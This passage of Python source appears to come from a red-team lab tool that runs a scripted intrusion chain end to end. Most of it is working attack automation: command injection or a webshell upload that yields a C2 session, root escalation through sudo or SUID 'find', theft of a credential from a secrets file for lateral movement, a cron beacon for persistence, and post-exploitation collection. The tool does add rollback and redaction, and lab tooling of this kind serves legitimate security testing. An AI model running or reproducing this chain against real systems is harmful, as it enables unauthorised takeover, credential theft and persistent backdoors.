    return {"url": str(ia["shell_url"]), "method": "POST", "headers": headers,
            "body": urlencode([(param, command)])}


def _phase_finding(plan_id: str, key: str, title: str, sev: str, target: str,
                   evidence: str, reason: str, repro: str = "",
                   state: str = "verified") -> Dict[str, Any]:
    eid = f"redteam-{plan_id}-{key}"
    return {
        "finding_id": eid, "db_id": 0, "target": target, "asset": target,
        "endpoint": target, "title": title, "sev": sev,
        "param": "", "sources": PLAN_SOURCE, "evidence": evidence,
        "repro": repro or "kara redteam-lab plan replay",
        "files": "evidence/redteam-results.json",
        "state": state, "reason": reason, "evidence_ids": [eid],
        "data_nature": PLAN_DATA_NATURE, "lab_plan": True, "redteam_lab": True,
    }


def _collect_run_commands(c2: RedteamC2, doc: Dict[str, Any],
                          events: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    out = []
    for item in doc.get("collection") or []:
        name = str(item.get("name") or "")
        sid = str(item.get("session") or "")
        command = str(item.get("command") or "")
        res = c2.run(sid, command, timeout=15)
        expect = item.get("expect_contains")
        ok = bool(res.get("ok") and not res.get("timed_out"))
        if expect is not None:
            ok = ok and str(expect) in (str(res.get("stdout") or "") + str(res.get("stderr") or ""))
        rec = {"name": name, "session": sid, "command": command,
               "ok": ok, "rc": int(res.get("rc") or 0),
               "stdout": str(res.get("stdout") or ""),
               "stderr": str(res.get("stderr") or ""),
               "timed_out": bool(res.get("timed_out"))}
        out.append(rec)
        events.append({"ts": time.time(), "phase": "collection", "name": name,
                       "session": sid, "ok": ok})
        if not ok:
            raise RedteamError(f"collection 命令失败：{name}")
    return out


def _rollback_paths(c2: Any, artifacts: List[Dict[str, str]]) -> Dict[str, Any]:
    """Remove target-side artifacts by session and verify each path is gone."""
    by_session: Dict[str, List[str]] = {}
    for item in artifacts:
        sid = str(item.get("session") or "")
        path = str(item.get("path") or "")
        if not sid or not path.startswith("/"):
            continue
        if path not in by_session.setdefault(sid, []):
            by_session[sid].append(path)
    removed: List[str] = []
    remaining: List[str] = []
    errors: List[str] = []
    for sid, paths in by_session.items():
        quoted = " ".join(shlex.quote(p) for p in paths)
        res = c2.run(sid, f"rm -f {quoted}", timeout=10)
        if not (res.get("ok") and not res.get("timed_out")):
            errors.append(f"{sid}: rm_failed")
        for path in paths:
            check = c2.run(sid, f"test ! -e {shlex.quote(path)}", timeout=5)
            if (check.get("ok") and not check.get("timed_out")
                    and int(check.get("rc") or 0) == 0):
                removed.append(path)
            else:
                remaining.append(path)
                errors.append(f"{sid}: present:{path}")
    return {"verified": not remaining and not errors,
            "removed": removed, "remaining": remaining, "errors": errors}


def run_redteam_plan(plan: Dict[str, Any], *, campaign: Optional[Campaign], engine: str,
                     timeout: int = 15, c2_factory: Any = None,
                     prober_factory: Any = None, progress: Any = None) -> Dict[str, Any]:
    """执行完整 redteam-lab 链路并返回可写入证据/报告的 results。"""
    doc = plan["doc"]

    def _notify(event: str, **payload: Any) -> None:
        if callable(progress):
            try:
                progress({"event": event, **payload})
            except Exception:  # noqa: BLE001
                pass
    c2_cfg = doc.get("c2") or {}
    c2 = (c2_factory or RedteamC2)(
        bind_host=str(c2_cfg.get("bind_host") or "127.0.0.1"),
        callback_host=str(c2_cfg.get("callback_host") or "127.0.0.1"),
        port=int(c2_cfg.get("port") or 0),
        token=secrets.token_urlsafe(24),
        agent_kind=str(c2_cfg.get("agent_kind") or "python"),
        agent_path=str(c2_cfg.get("agent_path") or "/opt/kara-agent"),
    )
    prober_cls = prober_factory or EngineProber
    prober = prober_cls(engine, timeout=min(10, int(timeout or 10)),
                        follow_redirects=False)
    events: List[Dict[str, Any]] = []
    phases: List[Dict[str, Any]] = []
    findings: List[Dict[str, Any]] = []
    collections: List[Dict[str, Any]] = []
    artifacts: List[Dict[str, str]] = []
    redactions: List[str] = [c2.token]
    plan_id = str(doc["plan_id"])
    session_timeout = min(30, max(10, int(timeout or 15)))
    rollback_done = False
    _notify("redteam_start", plan_id=plan_id, data_nature=PLAN_DATA_NATURE)
    c2.start()
    try:
        # 1. Initial access: real HTTP command injection or upload+webshell -> beacon.
        ia = doc["initial_access"]
        ia_kind = str(ia.get("kind") or "")
        _notify("redteam_phase_start", phase="initial_access", detail=ia_kind)
        sid = str(ia["session_id"])
        role = str(ia.get("session_role") or "user")
        cmd = _bootstrap_command(c2, sid, role)
        upload_status = 0
        if ia_kind == "http-file-upload":
            up_resp = prober(_req_for_upload(ia))
            if not isinstance(up_resp, dict) or int(up_resp.get("status") or 0) <= 0:
                raise RedteamError("initial_access 上传请求失败")
            upload_status = int(up_resp.get("status") or 0)
            resp = prober(_req_for_shell(ia, cmd))
            if not isinstance(resp, dict) or int(resp.get("status") or 0) <= 0:
                raise RedteamError("initial_access webshell 请求失败")
            if int(resp.get("status") or 0) >= 400:
                raise RedteamError(
                    f"initial_access webshell 返回 HTTP {int(resp.get('status') or 0)}")
        else:
            injected = str(ia["inject"]).replace("{command}", cmd)
            resp = prober(_req_for_injection(ia, injected))
            if not isinstance(resp, dict) or int(resp.get("status") or 0) <= 0:
                raise RedteamError("initial_access HTTP 请求失败")
        sess = c2.wait_session(sid, role=role, timeout=session_timeout)
        if ia_kind == "http-file-upload":
            artifacts.append({"session": sid, "path": str(ia["remote_path"]),
                              "kind": "uploaded_webshell"})
        body_excerpt = _redact_text(str(resp.get("body") or ""), redactions)[:1000]
        phase = {"name": "initial_access", "status": "verified", "session": sid,
                 "role": role, "http_status": int(resp.get("status") or 0),
                 "host": sess.get("host"), "uid": sess.get("uid"),
                 "response_excerpt": body_excerpt}
        if ia_kind == "http-file-upload":
            phase.update({"kind": ia_kind, "upload_status": upload_status,
                          "shell_url": str(ia.get("shell_url") or ""),
                          "remote_path": str(ia.get("remote_path") or "")})
        phases.append(phase)
        events.append({"ts": time.time(), "phase": "initial_access", "ok": True,
                       "session": sid, "http_status": phase["http_status"]})
        if ia_kind == "http-file-upload":
            findings.append(_phase_finding(
                plan_id, "initial-access", "初始访问：无限制文件上传写入 webshell 拿到 C2 会话",
                "critical", str(ia["url"]),
                f"上传 HTTP {upload_status} + webshell HTTP {phase['http_status']}；"
                f"会话 {sid} host={sess.get('host')} uid={sess.get('uid')}；"
                f"远端文件 {ia.get('remote_path')}",
                "redteam_upload_webshell_session_registered",
                f"POST 上传 {ia.get('filename')} 到 {ia['url']}，"
                f"经 {ia.get('shell_url')} 触发 bootstrap（token 已脱敏）"))
        else:
            findings.append(_phase_finding(
                plan_id, "initial-access", "初始访问：HTTP 命令注入拿到 C2 会话", "critical",
                str(ia["url"]),
                f"HTTP {phase['http_status']}；会话 {sid} host={sess.get('host')} uid={sess.get('uid')}",
                "redteam_initial_access_session_registered",
                f"请求 {ia.get('method','GET')} {ia['url']} 注入 bootstrap（token 已脱敏）"))
        _notify("redteam_phase_end", phase="initial_access", status="verified")

        # 2. Privilege escalation using sudo GTFOBins or SUID binaries.
        pe = doc["privilege_escalation"]
        pe_kind = str(pe.get("kind") or "none")
        _notify("redteam_phase_start", phase="privilege_escalation", detail=pe_kind)
        agent_kind = str(getattr(c2, "agent_kind", "python") or "python")
        if pe_kind in ("sudo-find", "sudo-argv", "suid-find", "suid-argv"):
            from_sid = str(pe["from_session"])
            to_sid = str(pe["to_session"])
            is_suid = pe_kind.startswith("suid")
            priv_bin = str(pe["suid_bin"] if is_suid else pe["sudo_bin"])
            if is_suid:
                stat_res = c2.run(
                    from_sid, f"stat -c '%u %a' {shlex.quote(priv_bin)}", timeout=10)
                stat_parts = str(stat_res.get("stdout") or "").strip().split()
                mode_ok = False
                try:
                    mode_ok = bool(int(stat_parts[1], 8) & 0o4000)
                except (IndexError, ValueError):
                    mode_ok = False
                if (not stat_res.get("ok") or len(stat_parts) < 2
                        or stat_parts[0] != "0" or not mode_ok):
                    raise RedteamError(f"SUID 配置未确认（{priv_bin}），停止提权")
                priv_note = (f"stat {priv_bin} -> uid={stat_parts[0]} "
                             f"mode={stat_parts[1]}（setuid root）")
            else:
                enum = c2.run(from_sid, "id; sudo -n -l", timeout=10)
                listing = (enum.get("stdout") or "") + "\n" + (enum.get("stderr") or "")
                if (not enum.get("ok") or priv_bin not in listing
                        or "NOPASSWD" not in listing):
                    raise RedteamError("sudo 配置未确认，停止提权")
                priv_note = f"sudo -n -l 显示 NOPASSWD: {priv_bin}"
            root_code = c2.bootstrap_code(to_sid, "root")
            suffix = ".sh" if agent_kind == "go" else ".py"
            root_path = f"/tmp/.kara_agent_{to_sid}{suffix}"
            artifacts.append({"session": from_sid, "path": root_path,
                              "kind": "root_bootstrap"})
            up = c2.upload(from_sid, root_path, root_code, 0o755)
            if not up.get("ok"):
                raise RedteamError("写入 root bootstrap 失败")
            runner_prefix = (shlex.quote(priv_bin) if is_suid
                             else "sudo -n " + shlex.quote(priv_bin))
            if pe_kind.endswith("find"):
                if agent_kind == "go":
                    spawn = (f"nohup {runner_prefix} /tmp -maxdepth 0 "
                             f"-exec {shlex.quote(root_path)} \\; >/dev/null 2>&1 &")
                else:
                    pybin_res = c2.run(from_sid, "command -v python3", timeout=10)
                    pybin_lines = str(pybin_res.get("stdout") or "").strip().splitlines()
                    pybin = pybin_lines[0].strip() if pybin_lines else ""
                    if not pybin.startswith("/"):
                        raise RedteamError("无法定位 python3 解释器")
                    spawn = (f"nohup {runner_prefix} /tmp -maxdepth 0 -exec {pybin} "
                             f"{root_path} \\; >/dev/null 2>&1 &")
            else:
                args_tpl = pe.get("args") or ["{agent}"]
                spawn_args = [str(a).replace("{agent}", root_path) for a in args_tpl]
                spawn = ("nohup " + runner_prefix + " "
                         + " ".join(shlex.quote(a) for a in spawn_args)
                         + " >/dev/null 2>&1 &")
            c2.run(from_sid, spawn, timeout=5)
            root_sess = c2.wait_session(to_sid, role="root", timeout=session_timeout)
            uid_check = c2.run(to_sid, "id -u", timeout=10)
            if not uid_check.get("ok") or str(uid_check.get("stdout") or "").strip() != "0":
                raise RedteamError("root 会话未通过 uid 0 校验")
            root_phase = {"name": "privilege_escalation", "status": "verified",
                          "session": to_sid, "host": root_sess.get("host"),
                          "uid": root_sess.get("uid"), "privilege_bin": priv_bin,
                          "privilege_mode": "suid" if is_suid else "sudo",
                          "kind": pe_kind}
            phases.append(root_phase)
            events.append({"ts": time.time(), "phase": "privilege_escalation",
                           "ok": True, "session": to_sid, "uid": 0,
                           "mode": root_phase["privilege_mode"]})
            bin_name = priv_bin.rsplit("/", 1)[-1]
            title = (f"权限提升：{'SUID' if is_suid else 'sudo'} {bin_name} "
                     f"获得 root C2 会话")
            findings.append(_phase_finding(
                plan_id, "privilege-escalation", title, "critical", str(ia["url"]),
                f"{priv_note}；root 会话 {to_sid} uid=0",
                f"redteam_{pe_kind.replace('-', '_')}_root_verified"))
            _notify("redteam_phase_end", phase="privilege_escalation", status="verified")
        elif pe_kind == "none":
            phases.append({"name": "privilege_escalation", "status": "skipped",
                           "reason": "kind=none"})
            _notify("redteam_phase_end", phase="privilege_escalation", status="skipped")
        else:
            raise RedteamError("不支持的提权类型")

        # 3. Lateral movement with credential leaked from root-readable secret config.
        lm = doc["lateral_movement"]
        lm_kind = str(lm.get("kind") or "none")
        _notify("redteam_phase_start", phase="lateral_movement", detail=lm_kind)
        if lm_kind == "none":
            phases.append({"name": "lateral_movement", "status": "skipped",
                           "reason": "kind=none"})
            _notify("redteam_phase_end", phase="lateral_movement", status="skipped")
        elif lm_kind == "http-master-token":
            from_root = str(lm["from_session"])
            to_lat = str(lm["to_session"])
            secret_res = c2.run(from_root, f"cat {shlex.quote(lm['secret_path'])}", timeout=10)
            if not secret_res.get("ok"):
                raise RedteamError("读取内网凭据文件失败")
            try:
                secret_doc = json.loads(secret_res.get("stdout") or "")
                leaked = str(secret_doc[lm["secret_key"]])
            except (ValueError, KeyError, TypeError) as exc:
                raise RedteamError(f"解析内网凭据失败：{type(exc).__name__}") from exc
            if not leaked:
                raise RedteamError("内网凭据为空")
            redactions.append(leaked)
            lat_role = str(lm.get("to_role") or "root")
            lat_cmd = _bootstrap_command(c2, to_lat, lat_role)
            lat_form = {str(lm["token_param"]): leaked,
                        str(lm["command_param"]): lat_cmd}
            if hasattr(c2, "http_post"):
                lat_res = c2.http_post(from_root, str(lm["url"]), lat_form, timeout=15)
                if not lat_res.get("ok"):
                    raise RedteamError("内网 HTTP 横向请求失败")
            else:
                # 兼容只有 exec 的旧 fake C2：在 Python 靶机侧构造同一 POST。
                client = (
                    "import urllib.parse, urllib.request\n"
                    f"data = urllib.parse.urlencode({lat_form!r}).encode()\n"
                    f"req = urllib.request.Request({str(lm['url'])!r}, data=data, method='POST')\n"
                    "print(urllib.request.urlopen(req, timeout=10).read().decode())\n"
                )
                client_b64 = base64.b64encode(client.encode("utf-8")).decode("ascii")
                c2.run(from_root, f"python3 -c \"import base64;exec(base64.b64decode({client_b64!r}).decode())\"",
                       timeout=15)
            lat_sess = c2.wait_session(to_lat, role=lat_role, timeout=session_timeout,
                                       expected_host=str(lm.get("expected_host") or "") or None)
            if lat_role == "root":
                lat_uid = c2.run(to_lat, "id -u", timeout=10)
                if not lat_uid.get("ok") or str(lat_uid.get("stdout") or "").strip() != "0":
                    raise RedteamError("横向会话未通过 uid 0 校验")
            phases.append({"name": "lateral_movement", "status": "verified",
                           "from_session": from_root, "to_session": to_lat,
                           "host": lat_sess.get("host"), "uid": lat_sess.get("uid")})
            events.append({"ts": time.time(), "phase": "lateral_movement", "ok": True,
                           "session": to_lat, "host": lat_sess.get("host")})
            findings.append(_phase_finding(
                plan_id, "lateral-movement", "横向移动：内网管理凭据 + 内网执行接口接管第二节点",
                "critical", str(ia["url"]),
                f"从 {from_root} 读取 {lm['secret_path']}；内网会话 {to_lat} host={lat_sess.get('host')} uid={lat_sess.get('uid')}",
                "redteam_lateral_session_verified"))
            _notify("redteam_phase_end", phase="lateral_movement", status="verified")
        else:
            raise RedteamError("不支持的横向移动类型")

        # 4. Persistence: install cron beacon, stop live root sessions, observe cron restart.
        per = doc["persistence"]
        persisted: List[Dict[str, Any]] = []
        per_kind = str(per.get("kind") or "none")
        _notify("redteam_phase_start", phase="persistence", detail=per_kind)
        if per_kind == "cron-beacon":
            for s in per["sessions"]:
                fsid = str(s)
                snapshot = {x["session_id"]: x for x in c2.snapshot_sessions()}.get(fsid)
                if not snapshot:
                    raise RedteamError(f"持久化会话不存在：{fsid}")
                safe = re.sub(r"[^A-Za-z0-9_.-]", "_", fsid)
                agent_suffix = ".sh" if agent_kind == "go" else ".py"
                agent_path = f"/usr/local/bin/kara_beacon_{safe}{agent_suffix}"
                cron_path = f"/etc/cron.d/kara-beacon-{safe}"
                pid_path = f"/tmp/kara_beacon_{safe}.pid"
                artifacts.extend([
                    {"session": fsid, "path": agent_path, "kind": "beacon_agent"},
                    {"session": fsid, "path": cron_path, "kind": "cron_entry"},
                    {"session": fsid, "path": pid_path, "kind": "beacon_pidfile"},
                ])
                code = c2.bootstrap_code(fsid, str(snapshot["role"]), pidfile=pid_path)
                if not c2.upload(fsid, agent_path, code, 0o755).get("ok"):
                    raise RedteamError(f"写入持久化 agent 失败：{fsid}")
                if agent_kind == "go":
                    cron_line = f"* * * * * root {shlex.quote(agent_path)} >/dev/null 2>&1\n"
                else:
                    pybin_res = c2.run(fsid, "command -v python3", timeout=10)
                    pybin_lines = str(pybin_res.get("stdout") or "").strip().splitlines()
                    pybin = pybin_lines[0].strip() if pybin_lines else ""
                    if not pybin.startswith("/"):
                        raise RedteamError(f"无法定位持久化 python3：{fsid}")
                    cron_line = f"* * * * * root {pybin} {agent_path} >/dev/null 2>&1\n"
                if not c2.upload(fsid, cron_path, cron_line, 0o644).get("ok"):
                    raise RedteamError(f"写入 cron 持久化失败：{fsid}")
                c2.run(fsid, "pgrep -x cron >/dev/null 2>&1 || /usr/sbin/cron; sleep 1", timeout=10)
                persisted.append({"session": fsid, "old_generation": int(snapshot["generation"]),
                                  "agent_path": agent_path, "cron_path": cron_path,
                                  "pidfile": pid_path, "role": snapshot["role"]})
                events.append({"ts": time.time(), "phase": "persistence", "action": "install",
                               "session": fsid})

            for item in persisted:
                try:
                    c2.stop_session(item["session"], timeout=5)
                except Exception:  # noqa: BLE001
                    pass
            restart_timeout = int(per.get("restart_timeout_seconds") or 90)
            deadline = time.monotonic() + restart_timeout
            restarted: List[Dict[str, Any]] = []
            for item in persisted:
                remain = max(1.0, deadline - time.monotonic())
                fresh = c2.wait_session(item["session"], role=item["role"],
                                        min_generation=item["old_generation"] + 1, timeout=remain)
                restarted.append({"session": item["session"], "generation": fresh.get("generation"),
                                  "pid": fresh.get("pid"), "host": fresh.get("host"),
                                  "uid": fresh.get("uid")})
            phases.append({"name": "persistence", "status": "verified",
                           "sessions": restarted, "restart_seconds": restart_timeout})
            events.append({"ts": time.time(), "phase": "persistence", "ok": True,
                           "sessions": [r["session"] for r in restarted]})
            findings.append(_phase_finding(
                plan_id, "persistence", "持久化：cron beacon 在杀掉原会话后自动重启并重新注册",
                "high", str(ia["url"]),
                "停止原会话后新 generation 到达：" + ", ".join(
                    f"{r['session']}#{r['generation']} pid={r['pid']}" for r in restarted),
                "redteam_cron_restart_verified"))
            _notify("redteam_phase_end", phase="persistence", status="verified")
        elif per_kind == "none":
            phases.append({"name": "persistence", "status": "skipped",
                           "reason": "kind=none"})
            _notify("redteam_phase_end", phase="persistence", status="skipped")
        else:
            raise RedteamError("不支持的持久化类型")

        # 5. Post-exploitation collection.
        _notify("redteam_phase_start", phase="collection",
                detail=f"{len(doc.get('collection') or [])} commands")
        collections = _collect_run_commands(c2, doc, events)
        phases.append({"name": "collection", "status": "verified",
                       "commands": len(collections)})
        findings.append(_phase_finding(
            plan_id, "collection", "后渗透采集：目标会话权限与证据已回传",
            "high", str(ia["url"]),
            "; ".join(f"{x['name']}={str(x['stdout']).strip()[:120]}" for x in collections),
            "redteam_collection_verified"))
        _notify("redteam_phase_end", phase="collection", status="verified")

        # 6. Optional rollback: verify every target-side artifact is gone, then stop sessions.
        rollback_info: Dict[str, Any] = {"verified": False, "removed": [],
                                         "remaining": [], "errors": []}
        _notify("redteam_phase_start", phase="rollback")
        if doc.get("rollback", True):
            rollback_info = _rollback_paths(c2, artifacts)
            stop_errors: List[str] = []
            for snap in c2.snapshot_sessions():
                try:
                    c2.stop_session(str(snap["session_id"]), timeout=4)
                except Exception:  # noqa: BLE001
                    stop_errors.append(str(snap.get("session_id") or "?"))
            rollback_done = bool(rollback_info.get("verified"))
            rollback_status = "verified" if rollback_done else "error"
            phases.append({"name": "rollback", "status": rollback_status,
                           "verified": rollback_done,
                           "removed": rollback_info.get("removed") or [],
                           "remaining": rollback_info.get("remaining") or [],
                           "errors": rollback_info.get("errors") or [],
                           "stop_errors": stop_errors})
            events.append({"ts": time.time(), "phase": "rollback", "ok": rollback_done})
            _notify("redteam_phase_end", phase="rollback", status=rollback_status)
            if not rollback_done:
                detail = (rollback_info.get("remaining") or []
                          or rollback_info.get("errors") or [])
                raise RedteamError("回滚验证失败：" + ", ".join(str(x) for x in detail))
        else:
            _notify("redteam_phase_end", phase="rollback", status="skipped")

        sanitized_sessions = []
        for snap in c2.snapshot_sessions():
            sanitized_sessions.append({
                "session_id": snap.get("session_id"), "role": snap.get("role"),
                "host": snap.get("host"), "user": snap.get("user"),
                "uid": snap.get("uid"), "pid": snap.get("pid"),
                "generation": snap.get("generation"),
            })
        out = {
            "schema": SCHEMA_RESULTS, "data_nature": PLAN_DATA_NATURE,
            "source": PLAN_SOURCE, "plan_id": plan_id,
            "plan_sha256": doc["plan_sha256"], "executed": True,
            "c2": {"bind_host": c2.bind_host, "port": c2.port,
                   "callback_host": c2.callback_host},
            "phases": phases, "sessions": sanitized_sessions,
            "collections": collections, "findings": findings, "events": events,
            "rollback": rollback_done, "rollback_verified": rollback_done,
            "rollback_details": rollback_info,
            "artifacts": artifacts,
            "stats": {"phases": len(phases), "sessions": len(sanitized_sessions),
                      "findings": len(findings), "collection_commands": len(collections)},
        }
        return _redact_obj(out, redactions)
    finally:
        if doc.get("rollback", True) and not rollback_done and artifacts:
            try:
                _rollback_paths(c2, artifacts)
                for snap in c2.snapshot_sessions():
                    try:
                        c2.stop_session(str(snap["session_id"]), timeout=3)
                    except Exception:  # noqa: BLE001
                        pass
            except Exception:  # noqa: BLE001
                pass
        try:
            prober.close()
        except Exception:  # noqa: BLE001
            pass
        try:
            c2.stop()
        except Exception:  # noqa: BLE001
            pass


def write_redteam_results(campaign: Campaign, results: Dict[str, Any]) -> str:
    path = os.path.join(campaign.root, "evidence", "redteam-results.json")
    _atomic_write(path, _dumps(results))
    campaign.manifest.add("evidence/redteam-results.json", source=PLAN_SOURCE,
                          observed_at=time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
                          data_nature=PLAN_DATA_NATURE)
    events_path = os.path.join(campaign.root, "evidence", "redteam-events.jsonl")
    lines = "".join(json.dumps(ev, ensure_ascii=False, sort_keys=True) + "\n"
                    for ev in results.get("events") or [])
    _atomic_write(events_path, lines.encode("utf-8"))
    campaign.manifest.add("evidence/redteam-events.jsonl", source=PLAN_SOURCE,
                          observed_at=time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
                          data_nature=PLAN_DATA_NATURE)
    return path


__all__ = [
    "SCHEMA_PLAN", "SCHEMA_RESULTS", "PLAN_DATA_NATURE", "PLAN_SOURCE",
    "RedteamError", "RedteamC2", "load_plan", "seal_plan", "validate_plan_targets",
    "run_redteam_plan", "write_redteam_results",
]
